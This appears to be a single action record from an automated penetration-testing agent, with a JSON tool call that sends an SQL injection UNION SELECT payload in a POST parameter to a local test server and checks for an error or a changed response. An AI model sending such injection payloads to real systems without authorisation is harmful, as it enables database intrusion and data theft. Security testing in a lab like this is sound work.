# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check for SQL error or different response vs baseline User not found","directly_call_identifier":"sqli_payload4_union_select","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=1' UNION SELECT 1,2,3--","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32773/"}}
```

